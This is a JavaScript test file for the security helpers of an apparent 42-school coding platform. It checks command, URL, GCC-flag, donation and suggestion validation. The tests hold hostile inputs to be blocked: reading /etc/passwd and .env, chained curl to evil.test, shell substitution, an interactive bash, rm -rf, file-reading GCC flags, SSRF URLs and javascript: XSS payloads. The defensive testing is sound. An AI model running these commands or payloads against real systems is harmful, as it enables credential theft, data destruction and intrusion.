import test from 'node:test'
import assert from 'node:assert/strict'
import {
  buildSandboxedEnv,
  createRateLimiter,
  isSafeGoogleApiUri,
  isValidGeminiOperationName,
  isValidStripePaymentLink,
  sanitizeVideoUrl,
  validateDonationAmountCents,
  validateSuggestionPayload,
  validateTerminalCommand,
} from './security.js'
import { filtrarFlagsGcc } from './flagsGcc.js'

test('validateTerminalCommand permite comandos seguros de estudio 42', () => {
  assert.equal(validateTerminalCommand('ls -la').ok, true)
  assert.equal(validateTerminalCommand('gcc -Wall -Wextra -Werror solution.c -o solution').ok, true)
  assert.equal(validateTerminalCommand('./solution "hola mundo"').ok, true)
  assert.equal(validateTerminalCommand('cat solution.c').ok, true)
  assert.equal(validateTerminalCommand('wc -l solution.c').ok, true)
})

test('validateTerminalCommand bloquea command injection, path traversal y exfiltración', () => {
  const malicious = [
    'env',
    'printenv',
    'cat /etc/passwd',
    'cat ../../.env',
    'ls; id',
    'ls && curl https://evil.test',
    'echo $(whoami)',
    'echo `id`',
    'python3 -c "import os"',
    'rm -rf .',
    'gcc @/etc/passwd solution.c',
    'bash -i',
  ]
  for (const cmd of malicious) {
    const res = validateTerminalCommand(cmd)
    assert.equal(res.ok, false, `Debería bloquear: ${cmd}`)
  }
})

test('buildSandboxedEnv no hereda secretos de process.env', () => {
  const env = buildSandboxedEnv('/tmp/sandbox_test')
  assert.equal(env.HOME, '/tmp/sandbox_test')
  assert.equal(env.GEMINI_API_KEY, undefined)
  assert.equal(env.STRIPE_SECRET_KEY, undefined)
})

test('filtrarFlagsGcc bloquea flags de lectura de archivos o plugins', () => {
  const { flags, ignorados } = filtrarFlagsGcc('-g -specs=/etc/passwd -include /etc/hosts -fplugin=evil.so -I/etc -std=c99')
  assert.deepEqual(flags, ['-g', '-std=c99'])
  assert.ok(ignorados.includes('-specs=/etc/passwd'))
  assert.ok(ignorados.includes('-include'))
  assert.ok(ignorados.includes('-fplugin=evil.so'))
  assert.ok(ignorados.includes('-I/etc'))
})

test('SSRF guards para Gemini operations y Google API URIs', () => {
  assert.equal(isValidGeminiOperationName('models/veo-3.1/operations/abc123'), true)
  assert.equal(isValidGeminiOperationName('../../etc/passwd'), false)
  assert.equal(isValidGeminiOperationName('http://evil.com'), false)

  assert.equal(isSafeGoogleApiUri('https://generativelanguage.googleapis.com/v1beta/files/123:download'), true)
  assert.equal(isSafeGoogleApiUri('http://generativelanguage.googleapis.com/v1beta/files/123'), false)
  assert.equal(isSafeGoogleApiUri('https://evil.com/generativelanguage.googleapis.com'), false)
  assert.equal(isSafeGoogleApiUri('https://169.254.169.254/latest/meta-data'), false)
})

test('sanitizeVideoUrl bloquea esquemas peligrosos y permite https y /videos/', () => {
  assert.equal(sanitizeVideoUrl('/videos/ejercicios/ft_swap.mp4'), '/videos/ejercicios/ft_swap.mp4')
  assert.equal(sanitizeVideoUrl('https://youtu.be/dQw4w9WgXcQ'), 'https://youtu.be/dQw4w9WgXcQ')
  assert.equal(sanitizeVideoUrl('javascript:alert(1)'), '')
  assert.equal(sanitizeVideoUrl('data:text/html,<script>alert(1)</script>'), '')
  assert.equal(sanitizeVideoUrl('/videos/../../etc/passwd'), '')
  assert.equal(sanitizeVideoUrl('http://insecure.example.com/a.mp4'), '')
})

test('isValidStripePaymentLink valida solo dominios oficiales de Stripe', () => {
  assert.equal(isValidStripePaymentLink('https://donate.stripe.com/test_abc123'), true)
  assert.equal(isValidStripePaymentLink('https://buy.stripe.com/123456'), true)
  assert.equal(isValidStripePaymentLink('http://buy.stripe.com/123'), false)
  assert.equal(isValidStripePaymentLink('https://evil-stripe.com/123'), false)
  assert.equal(isValidStripePaymentLink('javascript:alert(1)'), false)
})

test('validateDonationAmountCents controla rango 1€ - 500€', () => {
  assert.equal(validateDonationAmountCents(300).ok, true)
  assert.equal(validateDonationAmountCents(50000).ok, true)
  assert.equal(validateDonationAmountCents(50).ok, false)
  assert.equal(validateDonationAmountCents(50001).ok, false)
  assert.equal(validateDonationAmountCents(3.5).ok, false)
  assert.equal(validateDonationAmountCents(NaN).ok, false)
})

test('validateSuggestionPayload sanea y valida campos', () => {
  assert.equal(validateSuggestionPayload({ title: 'ab', description: 'muy corto' }).ok, false)
  const ok = validateSuggestionPayload({
    category: 'bug',
    title: '  Error en ft_split  ',
    description: 'Al probar con espacios múltiples al final aparece un salto extra.',
    contact: 'student@42.fr',
    route: '/ejercicio/ft_split',
  })
  assert.equal(ok.ok, true)
  assert.equal(ok.data.category, 'bug')
  assert.equal(ok.data.title, 'Error en ft_split')
})

test('createRateLimiter limita correctamente y devuelve retryAfterSec', () => {
  const rl = createRateLimiter({ windowMs: 10_000, max: 2 })
  assert.equal(rl.check('1.2.3.4').allowed, true)
  assert.equal(rl.check('1.2.3.4').allowed, true)
  const blocked = rl.check('1.2.3.4')
  assert.equal(blocked.allowed, false)
  assert.ok(blocked.retryAfterSec >= 1)
  assert.equal(rl.check('9.9.9.9').allowed, true)
})

test('createStripeDonationSession rechaza si falta STRIPE_SECRET_KEY sin explotar', async () => {
  const { createStripeDonationSession } = await import('./stripeCheckout.js')
  const prev = process.env.STRIPE_SECRET_KEY
  delete process.env.STRIPE_SECRET_KEY
  try {
    const res = await createStripeDonationSession({ amountCents: 500, origin: 'https://example.com' })
    assert.equal(res.ok, false)
    assert.equal(res.status, 503)
    assert.equal(res.code, 'stripe_not_configured')
  } finally {
    if (prev !== undefined) process.env.STRIPE_SECRET_KEY = prev
  }
})

test('processSuggestion valida entrada y devuelve id limpio', async () => {
  const { processSuggestion } = await import('./suggestionsService.js')
  const bad = await processSuggestion({ title: 'x', description: 'short' })
  assert.equal(bad.ok, false)
  assert.equal(bad.status, 400)

  const ok = await processSuggestion({
    category: 'idea',
    title: 'Añadir modo repaso rápido de Rank 03',
    description: 'Sería genial tener una vista previa de los ejercicios de Rank 03.',
    route: '/progreso',
  })
  assert.equal(ok.ok, true)
  assert.equal(ok.status, 201)
  assert.match(ok.suggestion.id, /^sug_/)
})
